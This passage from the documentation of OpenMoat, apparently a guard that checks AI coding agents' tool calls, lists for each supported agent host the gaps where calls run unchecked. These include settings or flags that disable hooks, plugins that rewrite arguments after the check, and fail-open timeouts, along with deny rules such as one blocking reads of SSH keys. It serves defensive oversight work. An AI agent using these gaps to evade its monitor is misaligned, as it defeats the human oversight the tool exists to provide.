  - **Codex.** Known gaps: web search, hosted tools, code mode's `exec`/`wait` and `request_permissions` are not hooked; what `write_stdin` types into a running command is not hooked, so a command that starts a shell, REPL, editor or login without its own commands needs review; reviews become denies; Codex skips a new or changed hook until the person trusts it in `/hooks`, and `[features] hooks = false` turns hooks off (`openmoat status` and `doctor` report that); a call runs unchecked if the guard cannot answer at all before the hook's time limit (stopped, or killed with the hook command). When the hook fails: blocks the call when `openmoat` is missing, cannot start or is killed (the hook command exits 2 with a reason itself then); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command).
  - **Cursor.** Known gaps: commands Cursor runs outside its sandbox (a rerun or call its Auto-review classifier approves, Run Everything mode, the CLI without `--sandbox enabled`) are not confined; file-tool reviews become denies; Task and tools that name no path are not hooked; a failed hook blocks the call. When the hook fails: runs the call when the hook is missing, crashes or times out, unless the hook entry sets `failClosed: true`; then it blocks the call.
  - **OpenClaw.** Known gaps: no OS sandbox from OpenMoat; parameters another plugin changes are undone, except where that plugin also asks for approval (OpenClaw then keeps the parameters the person approved) or runs after OpenMoat's last handler, at the same lowest priority or a lower one (`-Infinity`); OpenClaw's process input is not checked; calls run unchecked if the Gateway does not load the plugin (`openmoat status` and `doctor` say when it has not reported loading since it or OpenClaw changed); a failed or slow hook blocks the call. When the hook fails: blocks the call when OpenMoat's plugin throws or times out (OpenClaw's `before_tool_call` fails closed), and the plugin blocks when `openmoat` is missing, crashes or does not answer; runs the call unchecked when the Gateway does not load the plugin (a load error leaves the plugin `status: "error"` and the Gateway running).
  - **GitHub Copilot CLI.** Known gaps: a hook that cannot answer at all before its time limit (its process stopped) lets the call run; `disableAllHooks` in Copilot's user or a repository's `settings.json` turns the hook off (`openmoat status` and `doctor` report it); MCP tools are told apart from built-in ones only by name, so a changed server is traced by its `<server>-` prefix; reviews become denies in autopilot; no OS sandbox is configured. When the hook fails: blocks the call when the hook cannot start, crashes or exits non-zero; a slow hook is denied by the guard itself after 30 s, before the `timeoutSec` of 600 s `openmoat init` writes (ADR-120); runs the call when the guard cannot answer at all before that limit (stopped, or killed with the hook command) or the hook's file is gone.
  - **pi.** Known gaps: no OS sandbox from OpenMoat; pi has no approval step of its own, so a call OpenMoat defers runs; an input change by an extension pi loads after OpenMoat's (a package's) and an extension that replaces a built-in tool are not checked; a trusted project's `.pi` settings and extensions load with the agent's rights; calls run unchecked if pi does not load the extension (`openmoat status` and `doctor` report a settings entry that turns it off, and a session pi wrote since the extension or pi changed without the extension reporting that it loaded); a failed or slow hook blocks the call. When the hook fails: blocks the call when OpenMoat's extension throws (pi's `tool_call` fails closed), and the extension blocks when `openmoat` is missing, crashes or does not answer within 45 s; runs the call unchecked when pi does not load the extension (`--no-extensions`, or an `extensions` entry in pi's or a trusted project's settings that turns it off).
  - **Gemini CLI.** Known gaps: no OS sandbox from OpenMoat; in a folder Gemini CLI does not trust it runs no settings hooks at all and asks the person before every tool instead; a project's `.gemini/settings.json` can turn hooks off or add a hook that rewrites a call's arguments (`openmoat status` and `doctor` warn about one); extension hooks run beside OpenMoat's; a search without a `dir_path` is checked over the working directory and the `context.includeDirectories` of the user and project settings, not over directories added with `--include-directories` or `/directory add`; a hook that cannot answer at all before its time limit (its process stopped) lets the call run. When the hook fails: blocks the call when `openmoat` is missing or killed, which the hook command turns into exit 2 with a reason (ADR-109); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command): Gemini CLI has no fail-closed setting.
  - **OpenCode.** Known gaps: no OS sandbox from OpenMoat; OpenCode 1 plugins cannot prompt, so a review is a deny that says how to approve it; OpenCode before 1.3.4 is not supported; other plugins and custom tools run in OpenCode's process with the agent's rights, and a project's load at start with no prompt; a project's `-openmoat` turns OpenMoat off in OpenCode 2; OpenCode 2's `--auto` approves OpenMoat's reviews; the person's `!` shell commands are not checked; calls run unchecked if OpenCode does not load the plugin (`--pure`, `OPENCODE_PURE`, a load error; `openmoat status` and `doctor` say when it has not reported loading since it or OpenCode changed); a failed or slow hook blocks the call. When the hook fails: blocks the call when OpenMoat's plugin throws (OpenCode's `tool.execute.before` and `execute.before` fail closed), and the plugin blocks when `openmoat` is missing, crashes or does not answer within 45 s; runs the call unchecked when OpenCode does not load the plugin (OpenCode 1's `--pure` or `OPENCODE_PURE`, OpenCode 2's `-openmoat` in `plugins`, or an error loading it).
  - **Hermes Agent.** Known gaps: no OS sandbox from OpenMoat; what an `execute_code` script does itself is not checked (its tool calls are); a plugin, another hook's `modify` or tool middleware can rewrite a call's arguments after the check; terminal commands on a remote backend (docker, ssh, modal, …) are checked as local ones; the in-session `/yolo` toggle and `hermes -z` approve a review unseen without OpenMoat seeing it; relative paths are checked against the Hermes process's directory, not the session's; another profile, or `HERMES_SAFE_MODE=1`, runs without the hook; an internal error in Hermes's hook dispatcher runs the call unchecked; a changed `config.yaml` is caught on the next call. When the hook fails: blocks the call when the hook cannot start, times out, exits non-zero without a decision or prints something that is not JSON (`fail_closed: true`, which `openmoat init` sets), and when it has not answered within `plugins.hook_callback_timeout` (30 s by default); runs every call unchecked when the hook is not registered: missing from `config.yaml` or from `shell-hooks-allowlist.json` in a gateway, cron or ACP session, another profile, or `HERMES_SAFE_MODE=1`; runs a call unchecked when Hermes's own hook dispatcher raises an error, which it catches and proceeds past.
  - **Cline CLI.** Known gaps: the Cline VS Code extension is not covered (it reads hooks only from `~/Documents/Cline/Hooks` and a workspace's `.clinerules/hooks`); no OS sandbox from OpenMoat; `--yolo` runs no hooks, and `--config`, `--hooks-dir` or a moved `CLINE_DIR` that OpenMoat did not install into skip the hook; reviews become denies, and a deny ends Cline's run; Cline approves calls on its own by default (`--auto-approve`), so a call OpenMoat defers usually runs; another `PreToolUse` file or plugin can rewrite a call's input (`overrideInput`) after OpenMoat checked it (`openmoat status` and `doctor` name the ones they find), and a workspace's `.cline/hooks` and `.clinerules/hooks` run with the agent's rights (writing them needs review, `runs-later`; under `openmoat run` commands cannot write them); the provider's own `web_search` runs without a hook; on native Windows the script does not run. When the hook fails: blocks the call when `openmoat` is missing, crashes or answers nothing (OpenMoat's hook script prints Cline's `cancel` itself); a slow hook is denied by the guard itself after 30 s, before Cline's fixed 120 s limit (ADR-120); runs the call when the script cannot start (no `sh`, as on native Windows), when the guard cannot answer at all before Cline kills the script after 120 s (stopped, or killed with the script), and when Cline runs no hooks (`--yolo`); Cline has no setting that blocks a failed hook.
  - **goose.** Known gaps: no OS sandbox from OpenMoat; Code Mode's `execute_javascript` calls other tools without the hook, so it needs review (a deny in goose); goose loads plugins once, from the directory it starts in: a project's `.agents/plugins/` can add hooks or a plugin named `openmoat` that replaces OpenMoat's, and its `.config/goose/settings.json` can turn OpenMoat's off (`openmoat status` and `doctor` report goose not protected in a directory whose plugin replaces OpenMoat's, and warn about the settings and the other plugins' hooks); `plugins` in `config.yaml` can turn it off; the shell on Windows is `cmd` (or `GOOSE_SHELL`), which OpenMoat leaves to goose; with `GOOSE_PATH_ROOT` the moved plugin directory is pinned but not in the default policy; a changed `hooks.json` is caught on the next call. When the hook fails: blocks the call when the hook cannot start (goose runs it with `sh`, on Windows too), times out, gets no payload, exits non-zero without a block or prints anything but a decision (`on_failure: block`, which `openmoat init` sets); runs every call unchecked when goose does not load OpenMoat's plugin: listed in `disabledPlugins` of a `settings.json`, set `enabled: false` under `plugins` in `config.yaml`, replaced by a project plugin named `openmoat`, or a `hooks.json` goose cannot read.
  - **Antigravity CLI.** Known gaps: hook only: no OS sandbox from OpenMoat (`enableTerminalSandbox` is the person's to set, or `openmoat run`); what the hook sees is taken from the documentation: whether MCP and subagent calls fire hooks, and the name a hook receives for an MCP tool, are not documented, so `invoke_subagent`, `define_subagent` and `schedule` need review; a hook file or plugin of a project can add hooks that rewrite a call's arguments (`overwrite`) after OpenMoat checked it, and how a project's `.agents/hooks.json` merges with the person's is not documented (`openmoat status` and `doctor` warn about one, and report a project entry that sets OpenMoat's off); whether hooks run in a workspace the CLI does not trust and where `/hooks` keeps its on/off state are not documented; `--dangerously-skip-permissions` auto-approves permission requests, which OpenMoat cannot see (a saved `toolPermission: always-proceed` it reads, and a review there is a deny), and whether `force_ask` reaches a person there or under `-p` is not documented; a call in a multi-root session is decided against the first workspace; `PostToolUse` carries no output, so no injected-input checks; plugins under `~/.gemini/config/plugins` are written only by a person (`kernel-self`) but are not reported; the shell that runs hooks and `run_command` on Windows is not documented. When the hook fails: blocks the call when `openmoat` is missing, cannot start or is killed on Linux and macOS, because OpenMoat's hook command answers a deny itself then (Antigravity CLI 1.5.31 and later run the call after a hook that exits non-zero without output); on Windows, where the shell is not documented, the command has no such answer, so the call may run; a slow hook is denied by the guard itself after 30 s, before the 600 s `timeout` `openmoat init` writes (ADR-120); what a hook that cannot answer at all before that limit (stopped, or killed with the hook command) or output that is not its JSON does is not documented, so OpenMoat assumes the call runs then (the guard itself answers a deny on stdout, with exit 0, on every error it can catch).
  - **Qwen Code.** Known gaps: preview: built from Qwen Code's documentation and source, not yet run against a real `qwen`; no OS sandbox from OpenMoat (Qwen Code's own `--sandbox` is the person's to turn on); a hook that cannot answer at all before its time limit (its process stopped) lets the call run; a project's `.qwen/settings.json` may turn hooks off (`disableAllHooks`) or add a hook that rewrites a call's arguments (`updatedInput`), once the person approves it or trusts the folder (`openmoat status` and `doctor` warn about one); extension hooks run beside OpenMoat's; `--safe-mode` and `--bare` run no hooks; a change Qwen Code makes to `settings.json` itself (a model or theme) is drift until `openmoat init` or `openmoat doctor --accept`; on Windows the entry runs through PowerShell, which was not tried. When the hook fails: blocks the call when `openmoat` is missing, cannot start or is killed (the hook command exits 2 itself then, ADR-109); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command): Qwen Code has no setting that blocks a failed hook.
  - **Crush.** Known gaps: preview: built from Crush's documentation and source, not yet run against a real `crush`; no OS sandbox from OpenMoat; a hook that cannot answer at all before its time limit (its process stopped) lets the call run; reviews become denies; a call OpenMoat defers runs unasked under `--yolo`; the tool calls of a subagent (`agent`, `agentic_fetch`) fire no hook, so starting one needs review; a project's `crush.json`, `.crush.json` or `.crushrc` can add a hook that rewrites a call's arguments (`updated_input`), and a `.crushrc` is a Bash script Crush runs when it starts, with no trust prompt (`openmoat status` and `doctor` warn about the JSON files); Crush's `crushrc` files are not read by OpenMoat. When the hook fails: blocks the call when `openmoat` is missing, cannot start or is killed (the hook command exits 2 itself then, ADR-109); a slow hook is denied by the guard itself after 30 s, before the 600 s limit `openmoat init` writes (ADR-120); runs the call only when the guard cannot answer at all before that limit (stopped, or killed with the hook command): Crush has no setting that blocks a failed hook.
  - **Continue CLI.** Known gaps: the released Continue CLI does not run hooks, so OpenMoat cannot check its tool calls; run it under `openmoat run`. Continue's repository is no longer maintained and is read-only (github.com/continuedev/continue). When the hook fails: runs the call when the hook is missing, cannot start, exits non-zero other than 2, or times out (default 600 s).
  <!-- /generated -->

  A `review` becomes OpenClaw's approval request, which OpenClaw blocks when no
  one can answer it (no approval route, timeout).
  **OpenClaw runs every call unchecked when the Gateway does not load the plugin**
  (a plugin OpenClaw must load or refuse to run is tracked upstream in
  [openclaw/openclaw#147129](https://github.com/openclaw/openclaw/issues/147129)):
  `plugins.enabled: false`, `openmoat` in `plugins.deny` or missing from
  `plugins.allow`, the file or its `plugins.load.paths` entry removed, or a Gateway
  started with an `OPENCLAW_HOME`, `OPENCLAW_STATE_DIR` or `OPENCLAW_CONFIG_PATH` that
  names another configuration than the one `openmoat init` set up (`openmoat doctor` reports a
  shell whose variables disagree with the record; it cannot see the Gateway's). `moat
  init` refuses `plugins.enabled: false` and fixes the allow and deny lists;
  `kernel-self` denies the agent writes to `openclaw.json` (where it is), the plugin and
  the state directory, and the lock pins both files, so a change is caught on the next
  call the plugin sends, not when the Gateway reloads. Files an `$include` in
  `openclaw.json` merges in are not pinned. OpenClaw versions before 2026.5.6 skip the
  hook for skill commands ([CVE-2026-53845][cve-2026-53845], GHSA-68xw-r643-9p5w).
  A plugin that fails to load (a syntax error, an API OpenClaw dropped, a broken Node)
  is recorded with `status: "error"` and the Gateway starts without it; with no
  `before_tool_call` handler OpenClaw runs every call. The plugin therefore reports
  loading (`openmoat guard --heartbeat --host openclaw`, ADR-042), and `openmoat status`
  and `openmoat doctor` say "plugin not loaded yet" until it has reported, or sent a
  call, since `openmoat init` wrote it or the `openclaw` on the search path changed.
  OpenClaw keeps its sessions in a database its sign-in commands write too, so OpenMoat
  cannot tell a Gateway that ran without the plugin from one that has not run: for
  OpenClaw this stays a note, not "not protected". The report is information, not a
  check: an agent that already runs unchecked could forge one.
- **Gemini CLI: what its hook leaves open.** Gemini CLI has no fail-closed setting, so
  a `BeforeTool` hook that times out lets the call run (a killed one is blocked by the
  hook command's tail, ADR-109); `guard` denies on its own at its 30 s deadline, well
  inside the 600 s `openmoat init` sets (ADR-120), so only a guard that cannot answer at
  all (stopped) reaches Gemini CLI's timeout. Gemini CLI runs no
  settings hooks at all in a folder it does not trust (OpenMoat's included), and asks
  the person before every tool there instead. A project's `.gemini/settings.json` is
  merged over the user file in a trusted folder: it can set `hooksConfig.enabled: false`
  or name OpenMoat's entry in `hooksConfig.disabled`, and its own `BeforeTool` hooks
  run beside OpenMoat's and may rewrite a call's arguments (`hookSpecificOutput.tool_input`)
  after OpenMoat decided them; extension hooks can do the same. `kernel-self` denies the
  agent writing that file, the user file and the trust list, but a cloned repository
  can ship one: `openmoat status` and `openmoat doctor` warn about a project file that
  turns hooks off, adds hooks, sets a tool discovery command or starts MCP servers, and
  report Gemini CLI as not protected while the user file turns OpenMoat's hook off
  (which `openmoat init` pins as it finds it). `allow` skips none of Gemini CLI's
  own confirmations; a `review` makes Gemini CLI confirm even where its policy or YOLO
  mode would not. Its to-do, tracker, plan-mode and skill tools are not checked, nor a
  subagent invocation (the subagent's own tool calls are: a tool OpenMoat does not
  know, a browser subagent's navigation included, is checked for the paths, URLs and
  commands its arguments name). `web_fetch` names its URLs
  inside a prompt; one is checked as a `fetch`, and a prompt with several is refused.
  `read_mcp_resource` names no server, so a URI other than `file:` is `tool.unknown`.
  `run_shell_command` runs in its `dir_path`, which the model chooses: it is checked
  as a `cd` there before the command, and the project stays the one of the session's
  directory, so a `dir_path` never makes a directory the project. Without a
  `dir_path`, `grep_search` and `glob` search every directory of Gemini CLI's
  workspace, as `read_many_files` always does, and the hook payload names only the
  working directory: those calls need review (`unchecked`), Gemini CLI's own confirmation.
  The lock pins `~/.gemini/settings.json`, which Gemini CLI writes itself when the
  person picks a model, a theme, a sign-in method or a display setting; a change of
  only those keys is reported while calls are still decided, and any other change
  denies every call (`kernel-integrity`) until `openmoat doctor --accept` (below,
  "Some agent settings may drift"). There is no OS sandbox
  from OpenMoat for Gemini CLI; its own `--sandbox` (Seatbelt or a container) is the
  person's choice, or run it under `openmoat run`.
- **Hermes Agent: what its hook leaves open.** Hermes runs a `pre_tool_call` shell hook
  only while its exact command is approved in `shell-hooks-allowlist.json`; its gateway,
  cron, ACP and `mcp-serve` sessions skip an unapproved one with a log line and run
  every call unchecked. `openmoat init` writes that approval, the lock pins the file, and
  `openmoat status` and `openmoat doctor` report a hook it does not approve. With
  `fail_closed: true`, which `openmoat init` sets, a hook that cannot start, times out,
  exits non-zero without a decision or prints something that is not a JSON object
  blocks the call; Hermes reads any other value of the key as `false`, and `openmoat
  status` and `openmoat doctor` report OpenMoat's entry without it as not protected.
  Hermes runs the shell hook as a plugin callback under `plugins.hook_callback_timeout`
  (30 s by default), after which it blocks the call: the limit that ends first. The
  guard's deadline for Hermes is 25 s, that limit less its margin (ADR-120), so a slow
  call gets the guard's deny, and is blocked by Hermes if even that cannot come. Hermes's
  own dispatcher still lets a call run when it raises an exception itself
  (`_pre_dispatch_guards` in `model_tools.py` and `_pre_tool_block` in
  `agent/tool_executor.py` catch it and go on), which takes a Hermes bug and which no
  hook can see. `HERMES_SAFE_MODE=1`, Hermes's private
  safe-worker mode and every profile other than the one `openmoat init` set up run no
  OpenMoat hook; `kernel-self` denies the agent setting `HERMES_SAFE_MODE`, writing the
  home's `config.yaml`, allowlist, `.env`, `active_profile`, plugins and hooks, and
  running `hermes config set hooks…`/`approvals…`/`plugins…`/`HERMES_SAFE_MODE`, `hermes hooks revoke` and
  `hermes profile use`, and `runs-later` holds writes to another profile's files for review.
  A changed `config.yaml` is caught on the next call (Hermes has no settings-change hook,
  and a gateway drops a removed hook within about 30 s); the lock pins it without
  `mcp_servers` and the keys Hermes rewrites for a person's choice (`model`, `display`,
  `_config_version`), so any other change denies every call. Plugins, gateway hooks,
  another shell hook's `modify` reply and Hermes's tool middleware run in its process and
  can rewrite a call's arguments after OpenMoat decided; what an `execute_code` script
  does itself (file, process and network calls from Python) is not checked, though each
  tool it calls fires the hook; terminal commands on a remote backend (docker, ssh,
  modal, daytona, singularity, vercel) are checked as local ones. The payload's `cwd` is
  the Hermes process's directory, not the session's (which a `cd` in an earlier terminal
  call, or a Desktop, TUI or ACP workspace, moves): a file tool's relative path needs review
  (`unchecked`), and a terminal command's relative paths are checked against the
  process's directory. A `review` becomes Hermes's own approval request, which blocks with
  no person there; Hermes approves it unseen in YOLO mode, with `approvals.mode: off` and
  in cron, single-query or unattended sessions set to `approve`, so where OpenMoat sees
  one of those (`HERMES_YOLO_MODE` in the hook's environment, the settings in
  `config.yaml`) the review is a deny; the in-session `/yolo` toggle and `hermes -z` are not
  visible to the hook. There is no OS sandbox from OpenMoat for Hermes Agent; run it under
  `openmoat run`, or set its `terminal.backend` to a container.
- **OpenClaw tools OpenMoat does not check.** OpenClaw runs `before_tool_call`
  handlers highest priority first, gives each the call as it came, and runs the
  `params` of the last handler that returns some; a block is final, and the first
  approval request fixes the parameters (`runBeforeToolCall`, `src/plugins/hooks.ts`).
  OpenMoat's plugin decides at the highest priority and returns the parameters it
  decided on at the lowest (ADR-041), so another plugin's change is undone and the call
  that runs is the one OpenMoat checked. Two cases remain, as OpenClaw gives a plugin no
  way to see the merged result: a plugin that changes the call and asks for approval in
  the same answer keeps its change once a person approves its request (unchecked by
  OpenMoat), and a plugin registered at the same lowest priority after OpenMoat's, or at
  a lower one (`-Infinity`), runs after it. A change another plugin meant is undone too. Plugins run inside the Gateway
  with its rights and can change what any code there does. `process` input to a running `exec` session and Code Mode `exec`
  are `unparseable`, so they are left to OpenClaw; so is `exec` on Windows
  (PowerShell), and `nodes` `invoke`, which runs a command on a paired device, where
  no rule of this machine applies. Other `nodes` actions that act on a device (camera,
  screen, location, notifications, pairing approval) and `cron` `run`, `remove` and
  `wake` are `tool.unknown`, as are `message`, `sessions_*`, `subagents` and other
  plugins' tools: left to OpenClaw by the default policy, after what a plugin tool's
  arguments name (paths, URLs, commands) is checked. `exec` runs in its `workdir`,
  checked as a `cd` there before the command; the project stays the session's
  workspace. A `cron` job added or
  updated needs review (`runs-later`): the Gateway runs it later, a command job directly in
  its own process, which no hook sees; what the job will do is not checked.
  `code_execution` runs at the model provider and is not checked. A defer leaves
  `read`, `write` and `edit` to OpenClaw, which does not ask for them. OpenClaw's MCP
  servers (`mcp.servers` in `openclaw.json`) are pinned one by one (ADR-026); servers
  a plugin bundle brings in its own `.mcp.json` are not, and an `$include` where
  servers may come from holds back every OpenClaw MCP call. There is no OS sandbox
  from OpenMoat for OpenClaw; run the Gateway under `openmoat run` for one.
- **pi, when its hook fails.** pi has no command hook either: its "hook" is
  OpenMoat's extension (`crates/openmoat-hosts/src/host/pi/integration/openmoat.js`, written to
  `<agent dir>/extensions/openmoat.js`), which runs `openmoat guard` from pi's
  `tool_call` event. From pi 1.3.0's documentation and source (`docs/extensions.md`,
  "Errors and cleanup"; `dist/core/agent-session.js`), *unverified* against a running
  pi: a handler that throws blocks the call, and pi waits for a handler without a
  limit. The extension blocks when `openmoat` is missing or cannot start, crashes,
  exits other than 0 or 2, answers what it cannot read, or gives no answer within
  45 s; no output on exit 0 is no decision (a `defer`), and pi, which has no
  approval step, runs the call. A `review` is pi's confirmation dialog where pi has a
  screen (the terminal UI, RPC mode); in print and JSON mode it reaches pi as a deny
  that says how to approve it. **pi runs every call unchecked when it does not load
  the extension**: `pi --no-extensions` (`-ne`), an `extensions` entry in pi's
  `settings.json` that turns it off (`-extensions/openmoat.js`, or a `!` glob), the
  same in a trusted project's `.pi/settings.json`, which pi resolves first, or a pi
  started with a `PI_CODING_AGENT_DIR` other than the one `openmoat init` set up.
  `kernel-self` denies the agent writes to the extension, its directory, pi's
  `settings.json` and `trust.json` (wherever `PI_CODING_AGENT_DIR` puts them), and
  the lock pins the extension, so an edit of it stops every call. Under `openmoat run`
  the sandbox denies those writes to pi itself too, so pi cannot save its settings or
  a trust decision there. A project's
  `.pi/settings.json`, `.pi/extensions/` and `.pi/mcp.json` need review (`runs-later`);
  a write of `.pi/settings.json` whose content excludes OpenMoat's extension is denied
  (`project-settings`), as are a Codex `.codex/config.toml` with `[features] hooks =
  false` and an OpenCode `opencode.json` that removes OpenMoat's plugin, when the
  content the write leaves is known, and a shell command that creates or replaces one
  of those files where the agent would load it, whose content is not
  ([LIMITS.md](LIMITS.md), ADR-072).
  An extension that fails to load is a diagnostic and the session starts without it.
  The extension reports loading (`openmoat guard --heartbeat --host pi`, ADR-042):
  `openmoat status` and `openmoat doctor` say "plugin not loaded yet", a note, until it
  has reported or sent a call since `openmoat init` wrote it or the `pi` on the search
  path changed, and once pi has written a session since without either (pi with
  `--no-extensions`, or an extension that failed), they warn and report pi as not
  protected.
- **pi tools OpenMoat does not check.** pi runs `tool_call` handlers in extension
  load order and lets each change the call's input; an extension loaded after
  OpenMoat's (a pi package, a built-in extension) can change it after OpenMoat saw
  it, and an extension can register a tool under a built-in's name (`read`,
  `bash`), which OpenMoat then checks as the built-in. Extensions, including a
  trusted project's, run inside pi with the agent's rights. `codemode` scripts run in
  QuickJS without files or network; each tool a script calls is checked as its own
  call. An extension's own tool is `tool.unknown`, which the default policy defers
  and pi then runs: so its input is checked for every path and URL it names, by key
  or by look, and every command under a command key (POLICY.md §6), and a tool naming
  `~/.ssh/id_rsa` is denied. A tool that names what OpenMoat cannot recognise (a
  relative file name under a key it does not know) still runs unchecked. The MCP servers in pi's `mcp.json` and a project's `.pi/mcp.json` are pinned
  like every host's (ADR-026): a changed or new one holds back its own tool calls
  (`mcp__<server>__…`, the name as pi spells it) until a person accepts it. An
  `extensions` entry in pi's `settings.json` that excludes OpenMoat's extension
  (`-extensions/openmoat.js`, `!*.js`) makes `openmoat status` and `openmoat doctor`
  report pi as not protected, and one in a project's `.pi/settings.json`, or an
  extension in its `.pi/extensions/`, is warned about; `pi --no-extensions` is seen
  only afterwards, as a session written without the extension reporting (above). The
  extension does not freeze the input it checked, as OpenCode's plugin does: pi
  documents changing it as a feature, and a frozen input would block every call another
  extension changes. There is no OS sandbox from OpenMoat for pi;
  run pi under `openmoat run` for one.
- **OpenCode, when its hook fails.** OpenCode has no command hook either: its "hook"
  is OpenMoat's plugin (`crates/openmoat-hosts/src/host/opencode/integration/openmoat.js`,
  written to `plugins/openmoat.js` in `~/.config/opencode`, `$XDG_CONFIG_HOME/opencode`
  or `OPENCODE_CONFIG_DIR`), one file that OpenCode 1 (1.3.4 and later) loads through
  `server` and OpenCode 2 through `setup` (ADR-040), and which runs `openmoat guard` from
  OpenCode 1's `tool.execute.before` or OpenCode 2's `execute.before`. From the OpenCode
  1.19.4 source (`plugin/index.ts` `trigger`, `session/tools.ts`, `session/processor.ts`)
  and the 2.2.0 source (`core/src/plugin/hooks.ts`, `core/src/tool.ts`,
  `plugin/src/promise/adapter.ts`), *unverified* against a running OpenCode: a handler
  that throws blocks the call and the model sees the error (OpenCode 2.0.x: the call
  stops with an error of its own), and OpenCode waits for a handler without a limit or
  an abort signal. The plugin blocks when `openmoat` is missing or cannot start,
  crashes, exits other than 0 or 2, answers what it cannot read, or gives no answer
  within 45 s; no output on exit 0 is no decision (a `defer`), and OpenCode's own
  permission rules decide, which allow most tools by default. OpenCode 1 gives a plugin
  no way to prompt the person (its `permission.ask` hook is declared but not called since
  1.3.0), so a `review` reaches it as a deny that says how to approve it; on OpenCode 2
  the plugin puts the review to the person through `ctx.permission.assert` and forces OpenCode's `ask` effect
  (an `evaluate` hook), and a configured deny, a rejection or a client that cannot prompt
  (`opencode run` without `--auto`) blocks the call, while `--auto` (`--yolo`,
  `--dangerously-skip-permissions`) approves it unseen and the plugin cannot tell.
  **OpenCode runs every call unchecked when it does not load the plugin**: OpenCode 1's
  `opencode --pure` or `OPENCODE_PURE=1` (no external plugins), OpenCode 2's
  `-openmoat` or `-*` in a configuration's `plugins` (or the old `plugin`), or a
  `policies` entry denying `integration.use` of the plugin, an error while the plugin
  loads (OpenCode logs it and goes on), an OpenCode started with another
  `XDG_CONFIG_HOME`, `OPENCODE_CONFIG_DIR` or `HOME` than the one `openmoat init` set up,
  and OpenCode before 1.3.4, which loads no object plugin. `kernel-self` denies the
  agent writes to the plugin, its folders, the directory, the global configuration
  files (whose plugin list loads plugins and can remove OpenMoat's), OpenCode 2's
  background service settings (`service*.json`) and `~/.opencode`, and denies
  `opencode … --pure`, setting `OPENCODE_PURE`, `OPENCODE_CONFIG_DIR`, `OPENCODE_CONFIG`
  or `OPENCODE_CONFIG_CONTENT`, `opencode upgrade --major`, `opencode plugin --global`,
  OpenCode 2's `opencode plugin add|remove|update` and `opencode service set|unset`;
  writing a project's configuration needs review (`runs-later`); the lock pins the plugin, so
  an edit of it stops every call. `openmoat status` and `openmoat doctor` report
  OpenCode as not protected while the person's own `opencode.json[c]` removes the
  plugin, and warn about a removal in the configuration of the directory they run in
  and its project root (not of the parent directories OpenCode 2 also reads). The lock
  does not pin OpenCode's configuration files: a removed plugin calls no guard, so a
  pin would stop nothing in OpenCode, and OpenCode rewrites its global file itself.
  `openmoat init`, `status` and `doctor` ask the `opencode` on `PATH` for its version
  and do not set up, or report as not protected, one before 1.3.4. Setting
  `XDG_CONFIG_HOME` or `HOME` for a nested `opencode` is not denied. The plugin reports
  loading from `server` and from `setup` alike (`openmoat guard --heartbeat --host
  opencode`, ADR-042), and `openmoat status` and `openmoat doctor` say "plugin not loaded
  yet", a note, until it has reported or sent a call since `openmoat init` wrote it or
  the `opencode` on the search path changed; OpenCode keeps its sessions in a database
  that commands loading no plugin write too, so the note cannot become a warning.
- **OpenCode tools OpenMoat does not check.** OpenCode hands every plugin's hook the
  same object, and the tool runs with what it holds after the last plugin: OpenCode 1's
  `args`, OpenCode 2's `tool` and `input`. Plugins in OpenCode 1's global `plugin` list
  load before OpenMoat's, a project's and (in OpenCode 2) every configured one after it,
  and in OpenCode 2 any plugin may register a hook later still. OpenMoat's plugin
  freezes OpenCode 1's arguments, and in OpenCode 2 replaces `tool` and `input` with
  the checked name and a frozen copy that cannot be reassigned, so a later plugin that
  changes them throws and the call is blocked; a plugin tool that changes its own
  arguments fails the same way. For an OpenCode 2 shell command it checked, the plugin
  also pins the command and shell when OpenCode starts it (`shell` `create.before`);
  a shell hook registered before OpenMoat's, a change of the shell's working directory
  or environment, a plugin that replaces a tool's implementation (`tool.transform`) or
  advertises a tool under another name (a session `context` hook, so the hook sees the
  advertised name) are not caught. Plugins and custom
  tools (`tools/*.{js,ts}`) run in OpenCode's process with the agent's rights and can
  change what any code there does, OpenMoat's plugin included; a project's
  `.opencode/plugins/` and the plugins its `opencode.json` lists load at start with no
  prompt. `openmoat doctor` and `openmoat status` warn about the files in a project's
  `.opencode/plugins/` and about what its `opencode.json` and `.opencode/opencode.json`
  set (plugins, MCP servers, permission rules, a model endpoint, formatter and language
  server commands, `{file:…}` values), not yet about `.opencode/plugin/` or the `.jsonc`
  spellings; writes to all of them need review (`runs-later`). A plugin can register a tool
  under a built-in's name (`bash`), which OpenMoat then checks as the built-in. The
  person's `!` shell commands and the `` !`…` `` shell of a command template run
  outside the hook; writes to commands need review (`runs-later`). `task` (OpenCode 1) and
  `subagent` (OpenCode 2), a subagent whose calls are hooks of their own with its own
  session id, so taint and grants do not follow the parent session, `todowrite`,
  `skill`, `question`, Code Mode's `execute` (each tool call it makes is checked on its
  own) and OpenCode 2's `opencode_session_rename`, `opencode_worktree_list` and
  `opencode_models` are `ungoverned`. On Windows `bash` (`shell` in OpenCode 2) may run
  Git Bash, PowerShell or `cmd`, so it is `unparseable` and left to OpenCode. A tool OpenMoat does not know (a
  plugin's or custom tool's) is decided as an MCP tool of its name with what its
  arguments name, as Copilot CLI's are; MCP tools are `<server>_<tool>`, traced to the
  server names in OpenCode's configuration the plugin sends, the longest when several
  begin the name. The MCP servers under `mcp` (and OpenCode 2's `mcp.servers`) in
  OpenCode's global `config.json`, `opencode.json` and `opencode.jsonc` and a project's
  `opencode.json[c]` and `.opencode/opencode.json[c]` are pinned like every host's
  (ADR-026); servers from `~/.opencode/`, `OPENCODE_CONFIG`, `OPENCODE_CONFIG_CONTENT`,
  a remote `.well-known/opencode`, the parent directories OpenCode 2 also reads, or
  managed configuration are not. The directory `OPENCODE_CONFIG_DIR` names when
  `openmoat init` runs, or the guard's environment names, is protected like the
  configuration directory. There is no OS
  sandbox from OpenMoat for OpenCode; run it under `openmoat run` for one.

  `guard` writes the reason of every deny to stderr, so Codex honours its exit 2, and
  turns its own panics into a deny. A crash that bypasses that (killed, aborted, out of
  memory) or a missing binary leaves Codex and `cn` with no way to block: neither has a
  fail-closed setting. Claude Code has one since 2.1.295 (`onFailure: "block"` on a
  `command` hook: a hook that cannot start, crashes, exits other than 0 or 2, or times
